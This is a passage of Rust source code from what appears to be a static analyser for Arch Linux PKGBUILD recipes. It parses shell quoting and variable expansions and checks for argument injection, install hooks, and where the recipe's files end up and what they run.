                if !h.plain && (l.len() - l.trim_end_matches('\\').len()) & 1 == 1 { joined.pop(); if joined.is_empty() { return None; } } else { if joined.trim_start_matches('\t') == h.end { return None; } joined.clear(); }
                text += l;
                text.push('\n');
            };
            // What's in it runs as well.
            if !h.plain {
                let after = std::mem::replace(&mut self.i, from);
                let mut w = vec![];
                while self.i < to { if self.at(0) == b'\\' && self.at(1) == b'"' { w.extend(b"\\\""); self.i += 2; } else { self.inner(&mut w)?; } }
                if self.i != to { return None; }
                self.i = after;
                text = plainly(&String::from_utf8_lossy(&w));
                if h.tabs { text = text.lines().map(|l| l.trim_start_matches('\t').to_owned() + "\n").collect(); }
            }
            self.texts[h.n] = text;
        }
        Some(())
    }
    /// The next word, and whether nothing in it was quoted.
    fn word(&mut self) -> Option<(String, bool)> { let (w, plain) = self.marked()?; Some((unmarked(&w), plain)) }
    /// The same, with a sign for each that gives several words.
    fn marked(&mut self) -> Option<(String, bool)> {
        let (mut w, mut plain, mut odd, from) = (vec![], true, false, self.i);
        self.deep += 1;
        if self.deep > 80 { return None; }
        loop {
            odd |= matches!(self.at(0), b'\'' | b'"' | b'\\') && !w.contains(&b'=');
            match self.at(0) {
                b'\'' => { plain = false; self.i += 1; while self.at(0) != b'\'' { if self.at(0) == 0 { return None; } w.push(sign(self.at(0))); self.i += 1; } self.i += 1; }
                b'"' => { plain = false; self.i += 1; while self.at(0) != b'"' { self.inner(&mut w)?; } self.i += 1; }
                b'\\' => { if self.at(1) != b'\n' { plain = false; w.push(sign(self.at(1))); } self.i += 2; }
                // A list: only values.
                b'(' if w.ends_with(b"=") => {
                    let name = String::from_utf8_lossy(&w).trim_end_matches(['=', '+']).to_owned();
                    self.i += 1;
                    loop {
                        while matches!(self.at(0), b' ' | b'\t') || self.at(0) == b'\n' && self.here.is_empty() { self.i += 1; }
                        match self.at(0) {
                            b')' => break, b'#' => while !matches!(self.at(0), 0 | b'\n') { self.i += 1; }, b'(' | b'<' | b'>' | b'&' | b'|' | b';' => return None,
                            _ => for v in several(&self.marked()?.0).unwrap_or(vec!["?".into()]).iter().map(|v| unmarked(v)) {
                                let v = match v.strip_prefix('[').and_then(|v| v.split_once("]=")) { Some((k, v)) => { self.sums.push(k.into()); v.to_owned() } None => v };
                                self.learn(&format!("{name}={}", if v.contains(['*', '?']) { "?" } else { &v }));
                            },
                        }
                    }
                    self.i += 1;
                }
                b'$' if self.at(1) == b'\'' => {
                    plain = false;
                    self.i += 2;
                    while self.at(0) != b'\'' { match (self.at(0), self.at(1)) { (0, _) => return None, (b'\\', b'n') => { w.push(b'\n'); self.i += 2; } (b'\\', b't') => { w.push(b'\t'); self.i += 2; } (b'\\', c @ (b'\\' | b'\'')) => { w.push(c); self.i += 2; } (b'\\', _) => return None, (c, _) => { w.push(sign(c)); self.i += 1; } } }
                    self.i += 1;
                }
                b'$' if self.at(1) == b'"' => return None,
                b'{' => { w.push(OPEN as u8); self.i += 1; }
                b',' => { w.push(OR as u8); self.i += 1; }
                b'}' => { w.push(CLOSE as u8); self.i += 1; }
                0 | b' ' | b'\t' | b'\n' | b';' | b'|' | b'&' | b'(' | b')' | b'<' | b'>' => break,
                _ => { match self.at(0) { b'$' => w.push(BARE as u8), b'*' | b'?' | b'[' => w.push(WILD as u8), _ => {} } self.inner(&mut w)? }
            }
        }
        self.deep -= 1;
        self.odd = odd;
        (self.i > from).then(|| (String::from_utf8_lossy(&w).into_owned(), plain))
    }
    /// What means the same within double quotes and without any.
    fn inner(&mut self, w: &mut Vec<u8>) -> Option<()> {
        match (self.at(0), self.at(1), self.at(2)) {
            (0, ..) => return None,
            (b'\\', n, _) if n != 0 => { if !matches!(n, b'$' | b'`' | b'"' | b'\\' | b'\n') { w.push(b'\\'); } if n != b'\n' { w.push(sign(n)); } self.i += 2; }
            (b'$', b'(', b'(') => { self.i += 3; self.sum()?; /* Some number. */ w.extend(b"${#_}"); }
            (b'$', b'[', _) | (b'$', b'\\', b'\n') => return None,
            // That's all of it, whatever follows.
            (b'$', b'$', _) => { w.extend(b"${$}"); self.i += 2; }
            (b'$', b'(', _) => {
                self.i += 2;
                let from = self.i;
                self.commands(b')')?;
                let run = String::from_utf8_lossy(&self.s[from..self.i - 1]).trim().to_owned();
                // Those that only ever say a number.
                let number = ["vercmp ", "id -u", "nproc"].iter().any(|n| run.starts_with(n)) && !run.contains([';', '|', '&', '\n', '<', '>', '`']) && !run.contains("$(");
                w.extend(if number { &b"${#_}"[..] } else { b"$()" });
            }
            (b'`', ..) => return None,
            (b'$', b'{', _) => {
                self.i += 2;
                self.deep += 1;
                if self.deep > 80 { return None; }
                let mut v = vec![];
                while self.at(0) != b'}' {
                    match self.at(0) {
                        // Where quotes end isn't the same everywhere.
                        b'"' => { self.i += 1; while self.at(0) != b'"' { if matches!(self.at(0), b'}' | b'\'') { return None; } self.inner(&mut v)?; } self.i += 1; }
                        b'\'' => { self.i += 1; while self.at(0) != b'\'' { if matches!(self.at(0), 0 | b'}' | b'"' | b'`' | b'\\' | b'$') { return None; } v.push(self.at(0)); self.i += 1; } self.i += 1; }
                        b'<' | b'>' if self.at(1) == b'(' => return None,
                        _ => self.inner(&mut v)?,
                    }
                }
                self.i += 1;
                self.deep -= 1;
                self.variable(&String::from_utf8_lossy(&v))?;
                let n: String = v.iter().skip_while(|c| matches!(c, b'!' | b'#')).take_while(|c| c.is_ascii_alphanumeric() || **c == b'_').map(|c| *c as char).collect();
                self.used.insert(n);
                w.extend(b"${");
                w.extend(v);
                w.push(b'}');
            }
            // Where its name ends has to stay to be seen once the quotes are gone.
            (b'$', n, _) if n.is_ascii_alphabetic() || n == b'_' => {
                let rest = &self.s[self.i + 1..];
                let k = rest.iter().position(|c| !c.is_ascii_alphanumeric() && *c != b'_').unwrap_or(rest.len());
                if rest[k..].starts_with(b"\\\n") { return None; }
                let far = rest[k..].iter().position(|c| !matches!(c, b'"' | b'\'' | b'\\' | b'\n')).unwrap_or(0);
                let close = far > 0 && (rest[k + far].is_ascii_alphanumeric() || rest[k + far] == b'_');
                self.used.insert(String::from_utf8_lossy(&rest[..k]).into_owned());
                if close { w.extend(b"${"); w.extend(&rest[..k]); w.push(b'}'); } else { w.push(b'$'); w.extend(&rest[..k]); }
                self.i += 1 + k;
            }
            (b, ..) => { w.push(b); self.i += 1; }
        }
        Some(())
    }
}
impl Reader<'_> {
    /// What's between the brackets of a `${}`, which can do a lot besides naming one.
    fn variable(&mut self, s: &str) -> Option<()> {
        let far = s.strip_prefix('!');
        let t = far.or(s.strip_prefix('#')).unwrap_or(s);
        let (name, mut rest) = t.split_at(t.find(|c: char| !c.is_ascii_alphanumeric() && c != '_').unwrap_or(t.len()));
        if name.is_empty() { return (matches!(s, "@" | "*" | "#" | "?" | "$" | "!" | "-") || s.starts_with("@:") && s[2..].bytes().all(|b| b.is_ascii_digit())).then_some(()); }
        let mut all = false;
        if let Some(r) = rest.strip_prefix('[') { let (k, r) = r.split_once(']')?; all = matches!(k, "@" | "*"); if !all { self.sums.push(k.into()); } rest = r; }
        if far.is_some() && !all && !matches!(rest, "@" | "*") { self.names.push(name.into()); }
        if rest.starts_with('@') && !(far.is_some() && rest == "@") { return None; }
        let sets = rest.strip_prefix(':').unwrap_or(rest);
        if let Some(v) = sets.strip_prefix('=') { self.learn(&format!("{name}={v}")); }
        else if rest.starts_with(':') && !sets.starts_with(['-', '+', '?']) { self.sums.push(sets.into()); }
        Some(())
    }
}
fn sign(b: u8) -> u8 { if b == b'$' { SIGN as u8 } else { b } }
/// The first `=` is a sum's, in the brackets.
fn half(w: &str) -> bool { w.split('=').next().is_some_and(|n| n.contains('[') && !n.trim_end_matches('+').ends_with(']')) }
/// Whether what sets a variable does only that, to one that's named there. Written in any other way it isn't read at all.
fn sets_only(how: &str, w: &[&str]) -> bool {
    let options = match how { "read" => "rd", "export" => "", _ => "aArgx" };
    w.iter().all(|w| if let Some(o) = w.strip_prefix('-') { !o.is_empty() && o.chars().all(|c| options.contains(c)) && (how != "read" || o.len() == 1) } else { how != "read" || w.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_') })
}
fn is_set(w: &str) -> bool { w.split_once('=').is_some_and(|(n, _)| { let n = n.strip_suffix('+').unwrap_or(n); let n = n.split('[').next().unwrap_or(""); !n.is_empty() && n.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_') }) }

impl Script {
    /// None if it's written in a way that isn't understood here. A shell goes on after a 0, which is the end here.
    fn read(s: &str) -> Option<Self> {
        if s.contains(['\0', '\r', OPEN, OR, CLOSE, SIGN]) { return None; }
        let mut r = Reader { s: s.as_bytes(), i: 0, out: HashMap::new(), within: vec![], depth: 0, cases: 0, deep: 0, here: vec![], sets: HashMap::new(), texts: vec![], sums: vec![], names: vec![], maybe: 0, chain: false, sure: Arc::default(), unsure: HashSet::new(), used: HashSet::new(), lost: false, odd: false, outside: vec![], body: false };
        r.commands(0)?;
        if !(r.within.is_empty() && r.depth == 0 && r.cases == 0 && r.here.is_empty()) { return None; }
        // They may be set in there too, to a number.
        for s in r.sums.clone() { if s.contains("++") || s.contains("--") || s.replace("==", "").replace("!=", "").replace("<=", "").replace(">=", "").contains('=') { for n in names(&s) { r.learn(&format!("{n}=0")); r.learn(&format!("{n}=1")); } } }
        let t = Script { all: r.out, sets: r.sets, unsure: r.unsure, lost: r.lost, texts: r.texts, left: std::cell::Cell::new(200_000) };
        let named = |n: &String| t.sets.get(n).into_iter().flatten().all(|v| { let v = v.trim_end_matches("[@]"); !v.is_empty() && v.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_') });
        (r.sums.iter().all(|s| t.is_sum(s, 0)) && r.names.iter().all(named)).then_some(t)
    }
    /// Whether nothing but numbers can come of calculating this. A variable is calculated as well, and what's in brackets in there would run.
    fn is_sum(&self, s: &str, deep: u8) -> bool {
        // How many there are is a number too.
        let (mut t, mut rest) = (String::new(), s);
        while let Some((a, b)) = rest.split_once("${#") { let Some((n, b)) = b.split_once('}') else { return false }; if !n.trim_end_matches("[@]").trim_end_matches("[*]").bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_') { return false; } t = t + a + "0"; rest = b; }
        let t = t + rest;
        let s = t.as_str();
        if deep > 5 || self.is_over() || !s.chars().all(|c| c.is_ascii_alphanumeric() || " \t\n_+-*/%<>=!&|^~?:,.()#@${}".contains(c)) { return false; }
        // `$1` may be anything.
        let mut rest = s;
        while let Some((_, b)) = rest.split_once('$') { rest = b; let n = b.trim_start_matches('{'); if !(b.starts_with(['#', '?']) || n.starts_with(|c: char| c.is_ascii_alphabetic() || c == '_' || c == '#')) { return false; } }
        names(s).iter().all(|n| match self.sets.get(n) { Some(v) => v.iter().all(|v| v != "?" && self.is_sum(v, deep + 1)), None => is_nothing(n) || ["RANDOM", "SECONDS", "UID", "EUID", "LINENO"].contains(&n.as_str()) })
    }
    fn is_over(&self) -> bool { self.left.set(self.left.get().saturating_sub(1)); self.left.get() == 0 }
    /// The only value a variable ever has.
    fn value(&self, name: &str) -> Option<&str> { self.sets.get(name).filter(|v| v.len() == 1 && v[0] != "?" && !v[0].is_empty()).map(|v| v[0].as_str()) }
    /// With what's known of the variables put in.
    fn full(&self, s: &str, deep: u8) -> String {
        let (mut out, mut rest) = (String::new(), s);
        while let Some((a, b)) = rest.split_once('$').filter(|_| out.len() < 1024 && !self.is_over()) {
            out += a;
            let (name, after) = match b.strip_prefix('{').and_then(|b| b.split_once('}')) { Some(x) => x, None => b.split_at(b.find(|c: char| !c.is_ascii_alphanumeric() && c != '_').unwrap_or(b.len())) };
            // `${name%-bin}` and `${name%-*}` are common.
            let (n, cut) = name.split_once('%').unwrap_or((name, ""));
            match self.value(n).filter(|_| deep < 5).map(|v| self.full(v, deep + 1)) {
                Some(v) if name == n => out += &v,
                Some(v) if cut == "-*" => out += v.rsplit_once('-').map_or(v.as_str(), |v| v.0),
                Some(v) if !cut.contains(['%', '*', '?', '[', '$']) => out += v.strip_suffix(cut).unwrap_or(&v),
                _ => { out.push('$'); out += if name.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_') { name.to_owned() } else { format!("{{{name}}}") }.as_str(); }
            }
            rest = after;
        }
        out + rest
    }
    /// Everything that `name`, `{name%x}` and the like may be, if that's known and only letters, numbers and signs that mean nothing to anybody.
    fn texts_of(&self, name: &str) -> Option<Vec<String>> {
        let is_text = |s: &str| s.len() < 1024 && s.chars().all(|c| c.is_alphanumeric() || " _-+.:/@%=~,".contains(c));
        // What was calculated is a number.
        if name == "0" { return Some(vec![]); }
        let (name, how) = match name.strip_prefix('{') { Some(n) => { let n = n.strip_suffix('}')?; n.split_at(n.find(|c: char| !c.is_ascii_alphanumeric() && c != '_').unwrap_or(n.len())) } None => (name, "") };
        if !how.chars().all(|c| c.is_alphanumeric() || " _-+.:/@%=~,*#^?[]\\".contains(c)) { return None; }
        let mut v = match self.sets.get(name) {
            Some(v) => v.iter().map(|v| { let v = self.full(v, 0); (v != "?" && is_text(&v)).then_some(v) }).collect::<Option<Vec<_>>>()?,
            None if ["pkgdir", "srcdir", "startdir"].contains(&name) => vec!["/build".into()],
            None if name == "CARCH" => vec!["x86_64".into()],
            None if is_nothing(name) => vec![],
            None => return None,
        };
        v.push(how.trim_start_matches(['/', '%', '#', '^', ',', ':']).into());
        Some(v)
    }
    /// Everything a text may be once the variables in it have their values. None if that can't be told.
    fn may_be(&self, s: &str, sure: &[String], deep: u8) -> Option<Vec<String>> {
        if deep > 6 || self.is_over() || s == "?" { return None; }
        let (mut out, mut rest) = (vec![String::new()], s);
        while let Some((a, b)) = rest.split_once('$') {
            let (v, after) = if let Some(b) = b.strip_prefix('{') { let (n, after) = b.split_once('}')?; (self.values(n, sure, deep)?, after) }
                else if b.starts_with(['#', '?']) { (vec!["1".into()], &b[1..]) }
                else { let k = b.find(|c: char| !c.is_ascii_alphanumeric() && c != '_').unwrap_or(b.len()); (self.values(&b[..k], sure, deep)?, &b[k..]) };
            out = out.iter().flat_map(|o| v.iter().map(move |v| format!("{o}{a}{v}"))).collect();
            out.sort_unstable();
            out.dedup();
            if out.len() > 200 { return None; }
            rest = after;
        }
        Some(out.into_iter().map(|o| o + rest).collect())
    }
    /// The same for what's between the brackets of a `${}`.
    fn values(&self, s: &str, sure: &[String], deep: u8) -> Option<Vec<String>> {
        if s.starts_with('#') { return Some(vec!["1".into()]); }
        let (n, how) = s.split_at(s.find(|c: char| !c.is_ascii_alphanumeric() && c != '_').unwrap_or(s.len()));
        let how = match how.strip_prefix('[') { Some(h) => h.split_once(']')?.1, None => how };
        if how.contains('$') || n.is_empty() || n == "_" || n.starts_with(|c: char| c.is_ascii_digit()) { return None; }
        let mut v = vec![];
        for (_, all) in self.sets.iter().filter(|(k, _)| k.split('[').next() == Some(n)) { for a in all { v.extend(self.may_be(a, sure, deep + 1)?); } }
        match n {
            "pkgdir" | "srcdir" | "startdir" => v = vec!["/build".into(), String::new()],
            "CARCH" => v = vec!["x86_64".into(), String::new()],
            "pkgbase" if v.is_empty() => { v = self.values("pkgname", sure, deep + 1)?; v.push(String::new()); }
            // It may have been set somewhere else, or not yet.
            _ if !v.is_empty() || is_nothing(n) => if v.is_empty() || s[n.len()..].starts_with('[') && !s[n.len()..].starts_with("[@]") || self.lost || self.unsure.contains(n) || !sure.iter().any(|s| s == n) { v.push(String::new()); },
            _ => return None,
        }
        let Some(sign) = how.chars().next() else { return Some(v) };
        let part = how.trim_start_matches(sign);
        let cuts = |v: &String, end: bool| -> Vec<String> { if part.contains(['*', '?', '[', '\\']) { v.char_indices().map(|c| c.0).chain([v.len()]).map(|k| if end { v[..k].into() } else { v[k..].into() }).collect() } else { vec![v.clone(), if end { v.strip_suffix(part) } else { v.strip_prefix(part) }.unwrap_or(v).into()] } };
        Some(match sign {
            ',' if part.is_empty() => v.iter().flat_map(|v| [v.clone(), v.to_lowercase()]).collect(),
            '^' if part.is_empty() => v.iter().flat_map(|v| [v.clone(), v.to_uppercase()]).collect(),
            '%' => v.iter().flat_map(|v| cuts(v, true)).collect(),
            '#' => v.iter().flat_map(|v| cuts(v, false)).collect(),
            '/' => { let (a, b) = part.split_once('/').unwrap_or((part, "")); if a.is_empty() || a.starts_with(['#', '%']) || a.contains(['*', '?', '[', '\\']) || b.contains(['&', '\\']) { return None; } v.iter().flat_map(|v| [v.replace(a, b), v.replacen(a, b, 1)]).collect() }
            ':' | '-' | '=' | '+' if let Some(w) = how.trim_start_matches(':').strip_prefix(['-', '=', '+']) => { v.push(w.into()); v.push(String::new()); v }
            _ => return None,
        })
    }
    /// Whether a word may turn out to be something else than it looks like: an option, several words, or none. Each that it can be is looked at like one that's written there. One that can be anything mustn't stand where it could be an option, but for `install`, which gets names of all kinds: it's looked at what came of that.
    fn turns(&self, c: &Command, root: bool, check: &dyn Fn(&Command) -> Option<String>) -> Option<String> {
        const RISKY: [&str; 12] = ["sed", "awk", "tar", "bsdtar", "find", "sort", "install", "xargs", "desktop-file-install", "desktop-file-edit", "unzip", "ar"];
        const BOTH: [&str; 14] = ["=", "==", "!=", "<", ">", "-eq", "-ne", "-lt", "-le", "-gt", "-ge", "-nt", "-ot", "-ef"];
        const ONE: [&str; 20] = ["-n", "-z", "-e", "-f", "-d", "-r", "-w", "-x", "-s", "-L", "-h", "-b", "-c", "-p", "-S", "-t", "-u", "-g", "-k", "-O"];
        let first = c.words.first()?.as_str();
        let (risky, says, asks) = (RISKY.contains(&first), first == "printf", ["test", "["].contains(&first));
        if c.settled || !(risky || says || asks || root && !LOOKS.contains(&first)) { return None; }
        let bad = |w: &str| Some(format!("{first} {w}"));
        let any = |w: &str, v: &str| (c.wild.iter().any(|x| x == w) || c.loose.iter().any(|x| x == w)) && is_any(v);
        for (i, w) in c.words.iter().enumerate().take(if says { 2 } else { usize::MAX }).skip(1) {
            if (root || first != "install") && c.wild.contains(w) && is_any(w) { return bad(w); }
            if !w.contains('$') { continue; }
            let loose = c.loose.contains(w);
            let begin = if ["srcdir", "pkgdir", "startdir"].iter().any(|d| w.strip_prefix('$').is_some_and(|w| w.trim_start_matches('{').strip_prefix(d).is_some_and(|w| w.trim_start_matches('}').starts_with('/')))) { "/" } else { w.split('$').next().unwrap_or("") };
            if says || asks {
                // Only `-v` and a name behind it do more than say or ask something. Behind the last variable a name has nothing but these, and a bracket ends it.
                let tail = &w[w.rfind(['}', '$']).unwrap_or(0) + 1..];
                let op = |k: usize, o: &[&str]| c.words.get(k).is_some_and(|w| o.contains(&w.as_str()));
                let value = !loose && if says { !tail.ends_with(']') && tail.contains(|c: char| !c.is_ascii_alphanumeric() && !"_[]".contains(c)) } else { op(i + 1, &BOTH) || op(i - 1, &BOTH) || op(i - 1, &ONE) || c.words.len() == if first == "[" { 3 } else { 2 } };
                if value || !loose && !begin.is_empty() && !begin.starts_with('-') { continue; }
                if self.may_be(w, &c.sure, 0).is_none_or(|v| v.iter().flat_map(|v| if loose { v.split_whitespace().collect() } else { vec![v.as_str()] }).any(|v| v.starts_with("-v") || v.starts_with("-R") || any(w, v))) { return bad(w); }
                continue;
            }
            let Some(mut may) = self.may_be(w, &c.sure, 0) else {
                // Its name, or what makes it one, isn't all there.
                let half = begin.starts_with('-') && !begin.contains('=') || begin.is_empty() && gaps(w).trim_start_matches('*').starts_with('-');
                if half || risky && (root || !first.contains("install")) && (loose || begin.is_empty()) { return bad(w); }
                continue;
            };
            // One after the other.
            for (at, _) in w.match_indices("[@]") { if let Some(k) = w[..at].rfind('{') { may.extend(self.values(&w[k + 1..at], &c.sure, 0).into_iter().flatten()); } }
            may.sort_unstable();
            may.dedup();
            for m in may {
                let v: Vec<String> = if loose { m.split_whitespace().map(str::to_owned).collect() } else { vec![m] };
                if (root || first != "install") && v.iter().any(|v| any(w, v)) { return bad(w); }
                // Where it leads is looked at for all of them together.
                if !root && !v.iter().any(|v| v.starts_with('-')) { continue; }
                let words = c.words[..i].iter().cloned().chain(v).chain(c.words[i + 1..].iter().cloned()).collect();
                if let Some(x) = check(&Command { words, settled: true, sure: c.sure.clone(), from: c.from.clone(), text: c.text, input: c.input.clone(), ..Default::default() }) { return Some(x); }
            }
        }
        None
    }
    /// What runs if the variable that has the program in it turns out to have none.
    fn without(&self, n: &str, c: &Command) -> Option<Command> { (c.words.len() > 1 && (self.lost || self.unsure.contains(n) || !c.sure.iter().any(|s| s == n))).then(|| Command { words: c.words[1..].to_vec(), loose: c.loose.clone(), wild: c.wild.clone(), sure: c.sure.clone(), ..Default::default() }) }
    /// A path as seen from a folder, always written in the same way.
    fn at(&self, folder: &str, p: &str) -> String {
        let p = self.full(p, 0);
        let p = if p.starts_with(['/', '$']) { p } else { format!("{folder}/{p}") };
        if p.len() > 1024 { return "?".into(); }
        let (abs, parts) = (p.starts_with('/'), p.split('/').filter(|p| !p.is_empty() && *p != ".").collect::<Vec<_>>().join("/"));
        if abs { format!("/{parts}") } else { parts }
    }

    /// Which of its own files a recipe has pacman run, as far as that can be told, or what it says about one that isn't there.
    fn hooks<'a>(&self, own: &[&'a str]) -> Result<Vec<&'a str>, String> {
        // Nobody has those in a recipe itself.
        if let Some(h) = self.all.keys().find(|n| HOOKS.contains(&n.as_str())) { return Err(h.clone()); }
        let mut all = vec![];
        for v in self.sets.iter().filter(|s| s.0.split('[').next() == Some("install")).flat_map(|s| s.1).filter(|v| !v.is_empty()) {
            // Of one with something unknown in it, what's before and after that. It would be the same name in another folder if it had one.
            let f = if v == "?" { "*".into() } else { gaps(&self.full(v, 0)) };
            let f = f.trim_start_matches("./");
            let (from, to) = (f.split('*').next().unwrap_or(""), f.rsplit('*').next().unwrap_or(""));
            let fits = |n: &&&str| if f.contains('*') { !f.contains('/') && n.len() >= from.len() + to.len() && n.starts_with(from) && n.ends_with(to) } else { **n == f };
            let some: Vec<&str> = own.iter().filter(fits).copied().collect();
            if some.is_empty() { return Err(format!("install={v}")); }
            all.extend(some);
        }
        Ok(all)
    }
    /// `own` are the files beside it, and `trail` is where they lie, to which it adds. For pacman's own functions if `hook` is set.
    fn changes(&self, own: &[&str], trail: &mut Trail, hook: bool) -> Option<String> {
        // The shell and what it runs go by some of them.
        if let Some(n) = self.sets.keys().find(|n| steers(n.split('[').next().unwrap_or(""))) { return Some(format!("{n}=")); }
        // Words would end somewhere else.
        if self.unsure.contains("IFS") || self.sets.get("IFS").is_some_and(|v| v.iter().any(|v| v.contains(|c: char| !c.is_whitespace()))) { return Some("IFS=".into()); }
        // makepkg has functions too, and runs programs by their names. One with a `_` is the recipe's own.
        let mut next: Vec<&str> = self.all.keys().map(String::as_str).filter(|n| n.is_empty() || if hook { HOOKS.contains(n) } else { RUN.contains(n) || !n.starts_with('_') }).collect();
        next.sort_unstable();
        let mut seen: HashSet<&str> = next.iter().copied().collect();
        // Everything that runs, each with the folder it runs in. One that's called may be anywhere.
        let mut run: Vec<(&Command, String)> = vec![];
        let first = next.len();
        for i in 0.. {
            let Some(f) = next.get(i).copied() else { break };
            let (mut at, mut before) = (if i >= first { "?" } else if hook { "/" } else { "$srcdir" }.to_owned(), vec![]);
            for c in self.all.get(f).into_iter().flatten() {
                match c.words.first().map(String::as_str) {
                    Some("(") => { before.push(at.clone()); continue; }
                    Some(")" | "popd") => { at = before.pop().unwrap_or("?".into()); if c.words[0] == ")" { continue; } }
                    Some(w @ ("cd" | "pushd")) => { if w == "pushd" { before.push(at.clone()); } at = match c.words.iter().skip(1).find(|w| *w != "--") { Some(d) if d != "-" && !d.contains("..") => self.at(&at, d), _ => "?".into() }; }
                    _ => {}
                }
                run.push((c, at.clone()));
                if let Some((n, _)) = c.words.first().and_then(|w| self.all.get_key_value(w)) && seen.insert(n) { next.push(n); }
            }
        }
        // Files that are known to have come with the recipe. Once more, since functions may stand in any order.
        let mut ours: HashSet<String> = own.iter().map(|n| format!("$srcdir/{n}")).collect();
        for _ in 0..2 { for (c, at) in &run { let new = self.places(c, at, &ours); ours.extend(new); } }
        run.iter().find_map(|(c, at)| if hook { self.roots(c, 0) } else { self.wrong(c, at, &ours, 0) }).or_else(|| self.follow(&run, trail, hook)).or_else(|| (!hook).then(|| trail.strays()).flatten()).or_else(|| trail.said.iter().find_map(|s| starts_in(&s.text).find_map(|v| self.opens(v, trail, hook)).map(|w| format!("{}: {w}", s.name)))).or(self.is_over().then(|| "?".into()))
    }
    /// What's behind an `Exec=`, with whatever the variables in it may be.
    fn opens(&self, v: &str, trail: &Trail, hook: bool) -> Option<String> {
        let all = plainly(&self.full(v, 0));
        if let Some(w) = trail.starts(&all) { return Some(w); }
        // The program itself isn't known. A file that's there already has none of these.
        let lost = || (!hook && all.trim_start_matches('"').starts_with('$')).then(|| all.clone());
        self.sets.iter().filter(|s| uses(&all, s.0)).find_map(|(_, v)| v.iter().find_map(|v| if v == "?" || v.contains("$()") { lost() } else { trail.starts(v) }))
    }
    /// All that a command has to say, with whatever the variables in it may be. None if that isn't known.
    fn says(&self, c: &Command) -> Option<String> {
        let mut s = self.said(c);
        for (_, v) in self.sets.iter().filter(|v| uses(&s, v.0)).collect::<Vec<_>>() { for v in v { let v = plainly(&self.full(v, 0)); if v == "?" || v.contains("$()") { return None; } s = s + "\n" + &v; } }
        Some(s)
    }
    /// A path with a `*` for whatever isn't known of it.
    fn way(&self, at: &str, p: &str) -> String {
        let p = self.at(at, p);
        let mut root = ["$srcdir", "$pkgdir", "$startdir"].into_iter().find(|r| p.strip_prefix(r).is_some_and(|p| p.is_empty() || p.starts_with('/'))).unwrap_or("");
        let rest = gaps(&p[root.len()..]);
        let mut out: Vec<String> = if root.is_empty() && !rest.starts_with('/') { vec![] } else { vec![root.into()] };
        for s in rest.split('/').filter(|s| !s.is_empty()) {
            if s == ".." {
                if out.len() > 1 && !out[out.len() - 1].contains('*') { out.pop(); }
                else if out.len() == 1 && root == "$srcdir" { root = "$startdir"; out[0] = root.into(); }
                else { out = vec!["*".into()]; }
                continue;
            }
            out.push(match s.find(['?', '[', '{']) { Some(i) => format!("{}*{}", &s[..i], s.rfind(['?', ']', '}']).filter(|k| *k >= i).map_or("", |k| &s[k + 1..])), None => s.into() });
        }
        out.join("/")
    }
    /// The commands that come of one which runs others, with a `*` for what they're given.
    fn really(&self, c: &Command, deep: u8) -> Vec<Command> {
        self.left.set(self.left.get().saturating_sub(c.words.len() as u32));
        if deep > 8 || self.left.get() == 0 { return vec![]; }
        let w: Vec<&str> = c.words.iter().map(String::as_str).collect();
        let go = |w: Vec<String>| self.really(&Command { words: w, ..Default::default() }, deep + 1);
        match w.first().copied() {
            Some("xargs") => { let Ok((i, put)) = given(&w) else { return vec![] }; go(w[i..].iter().map(|x| put.map_or((*x).to_owned(), |p| x.replace(p, "*"))).chain(put.is_none().then(|| "*".into())).collect()) }
            Some("find") => (1..w.len()).filter(|i| matches!(w[i - 1], "-exec" | "-execdir" | "-ok" | "-okdir")).flat_map(|i| {
                let one: Vec<String> = w[i..].iter().take_while(|x| !matches!(**x, ";" | "+")).map(|x| x.replace("{}", "*")).collect();
                go(if matches!(w[i], "sh" | "bash") { ["cp", "*", "*"].map(str::to_owned).to_vec() } else { one })
            }).collect(),
            Some(f) if let Some(v) = f.strip_prefix('$').and_then(|n| self.sets.get(n.trim_matches(['{', '}']))) => v.iter().flat_map(|v| go(v.split_whitespace().map(str::to_owned).chain(c.words[1..].iter().cloned()).collect())).collect(),
            _ => vec![c.clone()],
        }
    }
    /// What a command reads if it writes something.
    fn reads(&self, c: &Command, at: &str) -> Vec<String> {
        let named = c.words.iter().skip(1).filter(|w| !w.starts_with('-') && !matches!(c.words[0].as_str(), "echo" | "printf"));
        named.chain(&c.input).map(|w| self.way(at, w)).chain(c.from.iter().flat_map(|f| self.reads(f, at))).collect()
    }
    /// Goes after everything that's the recipe's own to wherever it may be put, and says what's wrong with what may be run from there.
    fn follow(&self, run: &[(&Command, String)], trail: &mut Trail, hook: bool) -> Option<String> {
        // From where to where, whether that's a folder for sure, and whether it's the same file then.
        let mut moves: Vec<(Vec<String>, String, bool, bool)> = vec![];
        for (c, at) in run.iter().flat_map(|(c, at)| self.really(c, 0).into_iter().map(move |c| (c, at))) {
            let mut say = |name: &str, text: Option<String>| -> Option<String> {
                let to = self.way(at, name);
                // What isn't known is no script for sure.
                trail.said.push(Said { name: name.into(), whole: text.is_none(), text: text.unwrap_or_default() });
                trail.put(to, trail.said.len() - 1, true)
            };
            for (t, _) in written(&c) { if let Some(w) = say(t, self.says(&c)) { return Some(w); } moves.push((self.reads(&c, at), self.way(at, t), false, false)); }
            let w: Vec<&str> = c.words.iter().map(String::as_str).collect();
            match w.first().copied() {
                Some("sed") => if let Some(e) = edit(&w, self).filter(|e| e.place) { for f in &e.files { if let Some(w) = say(f, Some(e.scripts.join("\n"))) { return Some(w); } } },
                Some(x @ ("cp" | "mv" | "install" | "ln")) => {
                    let Some((from, to, folder)) = copied(&[&[if x == "ln" { "cp".to_owned() } else { x.to_owned() }], &c.words[1..]].concat()).map(|(a, b, c)| (a.into_iter().map(str::to_owned).collect::<Vec<_>>(), self.way(at, b), c)) else { continue };
                    let mut all: Vec<String> = from.iter().map(|f| self.way(at, f)).collect();
                    // One that's only linked is where the link says, seen from there.
                    if x == "ln" { let near = if folder { to.as_str() } else { to.rsplit_once('/').map_or("*", |t| t.0) }; all.extend(from.iter().map(|f| { let f = self.full(f, 0); if f.starts_with('/') { self.way(at, &format!("{}{f}", if hook { "" } else { "$pkgdir" })) } else { self.way(near, &f) } })); }
                    moves.push((all, to, folder, true));
                }
                // What it's called in there, and once it's out again, isn't known.
